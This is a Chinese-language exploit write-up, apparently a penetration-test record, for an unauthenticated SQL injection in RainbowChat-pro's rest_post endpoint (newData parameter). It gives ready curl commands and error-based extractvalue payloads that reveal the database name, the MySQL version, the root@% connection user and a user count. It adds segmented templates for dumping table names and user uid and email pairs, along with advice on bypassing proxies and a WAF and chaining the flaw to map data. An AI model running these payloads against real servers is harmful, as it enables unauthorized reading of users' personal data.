# RainbowChat rest_post newData SQL 注入（processorId=1016 / jobDispatchId=25 / actionId=7）

## 一句话
匿名 POST `/rainbowchat-pro/rest_post`，`newData` 被原样拼进 SQL 派生表的 `IN(...)`，单引号被过滤但双引号/括号/函数表达式直达解析器 → `extractvalue` 报错注入可读整库（连接用户 root@%）。实测库 `chat_pro`、MySQL 8.3.0、`missu_users` 10525 行。

## 前置条件
- 目标 rainbowchat-pro 面可达（例：`https://<TARGET>`）。
- **无需任何认证**：无 Cookie / Token / Authorization。
- 本机有代理时**必须 bypass**（curl `--noproxy '*'`，requests `proxies=None`），否则拿到代理页 → 假阴性。
- 只读查询，不要做写操作；≤1 req/s。
- 接口一律返回 HTTP 200，异常在 body 的 `returnValue` 里，判据看文本。

## 注入点与语句背景
请求体：
```json
{"processorId":1016,"jobDispatchId":25,"actionId":7,"newData":"<UID_LIST>","oldData":""}
```
`newData` 落到类似：
```sql
... IN(<newData>) a
  join group_base b on a.g_id=b.g_id and b.g_status=1
  left join missu_users c ...
```
即 `<newData>` 是裸拼接的字符串列表位点，输入在**结构层**被解析，不经过参数化/白名单。

## 逐步复现（8 枪实测形态）

### 0) 基线
```bash
curl -sk --noproxy '*' -X POST 'https://<TARGET>/rainbowchat-pro/rest_post' \
  -H 'Content-Type: application/json' -A "$ARTEX_UA" \
  --data-binary '{"processorId":1016,"jobDispatchId":25,"actionId":7,"newData":"406882","oldData":""}'
```
- 返回：HTTP 200，2362B
- `{"success":true,"returnValue":"[{\"g_id\":\"0000000481\",...},{\"g_id\":\"0000000452\",...}]"}`
- 说明参数被业务消费，正常返回该 uid 所属群组。

### 1) 双引号 —— 证明是字符串拼接
```json
"newData": "\"406882\"\""}
```
（即 `newData` 末尾多一个 `"`）
- 返回：HTTP 200，3461B
- `... SQLSyntaxErrorException: You have an error in your SQL syntax; ... near '")a  join group_base b on a.g_id=b.g_id and b.g_status=1 left join missu_users c' ...`

### 2) 右括号 —— 提前闭合派生表
```json
"newData": "\"406882)\"" }
```
- 返回：HTTP 200，3257B
- `SQLSyntaxErrorException: Every derived table must have its own alias`

### 3) 单引号对照组（重要，别误判「无注入」）
`newData` 分别为 `406882'` 与 `406882''`：
- 响应 md5 与基线完全相同（本目标基线 md5 `7e39293c40d6c86ac79abbad5265923b`）
- 结论：单引号被服务端过滤 → 但这与是否存在注入无关，因为本注入点根本不需要引号闭合。

### 4) 报错注入：读库名
```json
"newData": "extractvalue(1,concat(0x7e,(select database())))"}
```
- `SQLException: XPATH syntax error: '~chat_pro'`

### 5) 读版本与连接用户
```json
"newData": "extractvalue(1,concat(0x7e,(select version()),0x7e,(select current_user())))"}
```
- `XPATH syntax error: '~8.3.0~root@%'` → MySQL 8.3.0，**连接用户 root@%**（高权限）

### 6) 跨表只读：确认可读 IM 主表
```json
"newData": "extractvalue(1,concat(0x7e,(select count(*) from missu_users)))"}
```
- `XPATH syntax error: '~10525'`

## 取值模板（回显约 32 字节，需分段）
```text
extractvalue(1,concat(0x7e,(select database())))
extractvalue(1,concat(0x7e,(select schema_name from information_schema.schemata limit 0,1)))
extractvalue(1,concat(0x7e,substr((select group_concat(TABLE_NAME) from information_schema.tables where table_schema=database()),1,30)))
# 之后 31,30 / 61,30 / 91,30 ... 逐段推进
extractvalue(1,concat(0x7e,substr((select group_concat(CONCAT_WS(0x3a,user_uid,user_mail) SEPARATOR 0x2c) from missu_users),1,30)))
```
- `0x7e` = `~`，用作回显定界，方便正则 `XPATH syntax error: '~(.*)'`。
- 一次 `concat_ws` 多列 = 一枪多值，降低请求数。

## 判据（三条全中才算成立）
1. 基线与「单引号对照」md5 一致，但双引号/括号触发 `SQLSyntaxErrorException` → 输入进了解析器，不是普通校验失败。
2. `extractvalue`/`updatexml` 返回 `XPATH syntax error: '~<可控内容>'`，且内容随子查询变化。
3. 子查询可跨表（`information_schema`、业务表），返回确定值（如 10525 行），且重复请求稳定。

## 失败/误判的常见原因
| 现象 | 原因 |
|---|---|
| 拿到代理页、TLS 重置、空包 | 未 `--noproxy '*'` / `proxies=None` |
| 只按 HTTP 500 判定 → 认为无注入 | 该接口异常也回 200，必须 grep body |
| 试了 `'` 无报错 → 判定无注入 | 单引号被过滤；本点位不需要闭合引号，直接拼表达式 |
| 只看到半截字符串 | `extractvalue` 回显上限 ~32B，未用 `substr` 分段 |
| 统一拦截页而非业务 JSON | 前置 WAF/站点防火墙，先确认直连源站、再谈 payload 编码 |
| `IN(...)` 语法要列表 | 空 `newData` 或明显非法结构可能被前置校验；先用真实 uid 做基线 |

## 影响与延伸
- 数据库连接用户 `root@%` → 全库可读（IM 用户表、群、好友关系、可能的业务/财务表）。
- `newData` 传裸 uid 列表即可反查任意 uid 的群/成员/资料（与上面注入同一入口）→ 可与本库其它 rainbowchat 条目（actionId=7 好友名单、actionId=23 用户目录、钱包余额查询）串联做数据面测绘。
- 仅做只读验证；未尝试写库/提权（`INTO OUTFILE`、`sys_exec` 等未测，勿在报告里当实锤）。
